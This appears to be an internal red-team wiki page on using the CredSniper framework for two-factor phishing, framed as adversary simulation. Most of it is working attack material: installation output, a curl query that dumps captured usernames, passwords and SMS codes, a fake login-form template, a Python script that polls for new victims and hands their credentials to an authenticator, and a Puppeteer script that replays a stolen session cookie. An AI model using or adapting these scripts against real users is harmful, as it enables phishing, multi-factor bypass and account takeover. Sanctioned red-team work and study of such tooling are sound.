# CredSniper Usage For Adversary Simulation

- [Overview](#CredSniperUsageForAdversarySimulation-Overview)
- [Installation](#CredSniperUsageForAdversarySimulation-Installation)
- [Harvesting Credentials](#CredSniperUsageForAdversarySimulation-HarvestingCredentials)
- [Modules](#CredSniperUsageForAdversarySimulation-Modules)
  - [Things to keep in mind](#CredSniperUsageForAdversarySimulation-Thingstokeepinmind)
- [Make Use of the Harvested Credentials](#CredSniperUsageForAdversarySimulation-MakeUseoftheHarvestedCredentials)
  - [Components](#CredSniperUsageForAdversarySimulation-Components)
    - [Example Scripts](#CredSniperUsageForAdversarySimulation-ExampleScripts)
    - [Example Ingestor Script](#CredSniperUsageForAdversarySimulation-ExampleIngestorScript)
    - [Example Authenticator Script](#CredSniperUsageForAdversarySimulation-ExampleAuthenticatorScript)
    - [Example Screenshot Script](#CredSniperUsageForAdversarySimulation-ExampleScreenshotScript)

# Overview

CredSniper is a useful framework for 2FA phishing. It allows full customisation of intermediate phishing pages, with a handy API to dump captured credentials.

# Installation

It can be downloaded from their [GitHub](https://github.com/ustayready/CredSniper) page.

Setting it up is quite simple, just run "install.sh" as root and select the module to use.

**Note: We are not interested in deploying SSL as that part will be handled by our nginx proxy**

Make sure the **SSL option** is set to **n** and **hostname for certificate** field is set to **localhost**

```
$ ./install.sh
Module to deploy (ex: gmail)? example
Final redirect URL: https://www.google.com
Enable SSL? [Y/n] n
Enable two-factor phishing? [Y/n] Y
Enter hostname for certificates (ex: app.example.com): localhost
Port to listen on (default: 80/443)? 80

[*] Preparing environment...
[*] SSL Enabled: n
[*] Hostname: localhost
[*] Two-factor: Y
[*] Loading Module: example
[*] Port: 80
[*] Destination URL: https://www.google.com
[*] Starting credsniper w/ flags:  --twofactor --verbose
...
[*] CredSniper v1 - Mike Felch (@ustayready)
[2018-06-12 14:43] Module: example
[2018-06-12 14:43] Port: 80
[2018-06-12 14:43] Use SSL: False
[2018-06-12 14:43] 2FA Enabled: True
[2018-06-12 14:43] API: Loaded
[2018-06-12 14:43] API Token: nMwK42QAqd1qZxReyWsad3lyzdBrRKPo
[2018-06-12 14:43] Final URL: https://www.google.com
[2018-06-12 14:43] Hostname: localhost
 * Serving Flask app "credsniper" (lazy loading)
 * Environment: production
   WARNING: Do not use the development server in a production environment.
   Use a production WSGI server instead.
 * Debug mode: off
 * Running on http://0.0.0.0:80/ (Press CTRL+C to quit)
```

After it's finished doing its things, your phishing site will be spawned on port 80.

It will also give you an API token to query for harvested credentials.

# Harvesting Credentials

To query for harvested credentials, use the API token and visit the following endpoint:

```
$ curl "http://localhost/creds/view?api_token=nMwK42QAqd1qZxReyWsad3lyzdBrRKPo" -s | python -m json.tool
{
    "creds": [
        {
            "city": "",
            "cred_id": "f3f17c94-05aa-412f-b198-f2d81a093e19",
            "ip_address": "127.0.0.1",
            "module": "example",
            "password": "Password1",
            "region": "",
            "seen": false,
            "two_factor_token": "153666",
            "two_factor_type": "sms",
            "username": "victim@example.com",
            "zip_code": ""
        }
    ]
}
```

# Modules

All modules are stored in the "modules" directory. By default, CredSniper is shipped with a Gmail and an Example module.

To make your own module, simply copy the Example module (to remain the module's structure) and make necessary changes.

e.g. Let's say we want to make a "horse" module

1. $ cp -r example/ horse/ && cd horse/

2. rename "example.py" to "horse.py"

3. Edit "horse.py" to fit your customised phishing pages

## Things to keep in mind

- The HTTP endpoints you are using will need to be defined with a handler function in the "init" function.

e.g.

```
...
class ExampleModule(BaseModule):
    def __init__(self, enable_2fa=False):
        super().__init__(self)

        self.set_name('horse')
        self.add_route('main', '/')
...
```

- In the endpoint handler function, there are a few things you can specify:

1. next\_url (URL of the next page where the user will be redirected to, such as the 2fa tokens page)

2. template (specify the name of the template html file to be rendered)

3. actions like get username from request.values.get('username')

- All templates are stored in the "templates" directory. (e.g. horse/templates/\*). In the template html file, you can use "{ { next\_url } }" to specify where to POST form to:

e.g.

```
<form role="form" action="{{ next_url }}" method="POST">
    <fieldset>
        <div class="form-group">
            <input class="form-control" placeholder="E-mail" name="username" type="email" autofocus="">
        </div>
        <div class="form-group">
            <input class="form-control" placeholder="Password" name="password" type="password" value="">
        </div>
        <div class="checkbox">
            <label>
                <input name="remember" type="checkbox" value="Remember Me">Remember Me
            </label>
        </div>
        <button type='submit' class="btn btn-sm btn-success">Login</a>
    </fieldset>
</form>

```

# Make Use of the Harvested Credentials

CredSniper does not do anything with the credentials. Depending on your goals, you could build something custom to make use of the harvested credentials.

Following is an example structure we could use to log in to the legit app and use headless Chrome to screenshot a post-authenticated page for us:

## Components

- A script to ingest the captured credentials automatically (like pull the creds every 5 seconds)

- A script to handle authentication using the captured credentials. This should ideally give us valid session cookies on the legit site

- A node.js script to use the session cookies generated by the authenticator script and screenshot (headless chrome) a post-auth page on the legit site for us

#### Example Scripts

Below are some example scripts we ran on a jobs (2FA phishing -> screenshot post-auth page)

Notes: Those scripts were written in a rush so they are not perfect (no command line argument parser and blah blah blah). But hey, it worked

The example scripts are here so you get an idea

#### **Example Ingestor Script**

```
import sched, time
import requests
import json
import sys
import subprocess

class Ingest:
        def __init__(self, campaign_target, server, api_token):

                # Setting up campaign target (this is the domain we are going to auth against)
                self.campaign_target = campaign_target

                # If the provided credSniper API host ends with a slash, strip it
                if server[-1] == "/":
                        self.server = server[:-1]
                else:
                        self.server = server

                # API token to talk to the credSniper API and get creds
                self.api_token = api_token

                # wait for 5 seconds before pulling from credSniper API again
                self.wait = 5

                print "[*] CredSniper host is on: %s" % self.server
                print "[*] Loaded api token: %s" % self.api_token
                print "[*] Pulling creds at a %d second(s) interval\n" % self.wait

                # create a list to stash identifiers of seen creds
                self.seen_creds = []

                # Run the task scheduler that calls self.ingest()
                self.s = sched.scheduler(time.time, time.sleep)
                self.s.enter(self.wait, 1, self.ingest, (self.s,))
                self.s.run()

        def ingest(self,sc):
                pull_creds = json.loads(requests.get("%s/creds/view?api_token=%s" % (self.server, self.api_token)).text)
                for i in pull_creds['creds']:
                        if i['cred_id'] not in self.seen_creds:
                                username =  i['username']
                                password = i['password']
                                token = i['two_factor_token']
                                print "[+] Found new victim: "
                                print "[+] Username: %s" % username
                                print "[+] Password: %s" % password
                                print "[+] 2FA Token: %s" % token

                                # Adding the cred_id as seen to the list
                                self.seen_creds.append(i['cred_id'])

                                # Pass the creds to authentication
                                print "[*] Passing credentials to authentication for screenshots\n"
                                subprocess.call(["python","auth.py", self.campaign_target, username, password, token])
                
                self.s.enter(self.wait, 1, self.ingest, (sc,))


if __name__ == "__main__":
        if len(sys.argv) == 4:
                Ingest(sys.argv[1],sys.argv[2], sys.argv[3])
        else:
                print "Usage: %s $legit_site http(s)://credsniper_host $api_token" % sys.argv[0]
```

#### Example Authenticator Script

This should be different per app.

We used Python requests.Session() to handle this part for us.

#### Example Screenshot Script

Dependencies: google-chrome, node (tested on v8.10.0), [puppeteer](https://github.com/GoogleChrome/puppeteer)

```
/*
arguments 0 : target site
arguments 1 : username
arguments 2 : JSESSIONID
arguments 3 : screenshot file name
*/

var arguments = process.argv.slice(2);

var site_to_screenshot = "https://" + arguments[0] + "/some_post_auth_endpoint";

var screenshot_name = "./screenshots/" + arguments[1] + "-" + arguments[3] + ".png";

const puppeteer = require('puppeteer');

puppeteer.launch().then(async browser => {
  const page = await browser.newPage();

  await page.setCookie({
    'value': arguments[2],
    'domain': arguments[0],
    'expires': Date.now() / 1000 + 1000,
    'name': 'JSESSIONID' //authentication cookie
  });
  await page.setViewport({ width: 1920, height: 1080});
  await page.goto(site_to_screenshot, {waitUntil: 'networkidle0'});
  await page.screenshot({path: screenshot_name, fullPage: true});
  await browser.close();
  console.log("[+] Screenshot saved as: " + screenshot_name + "\n");
});
```

```

```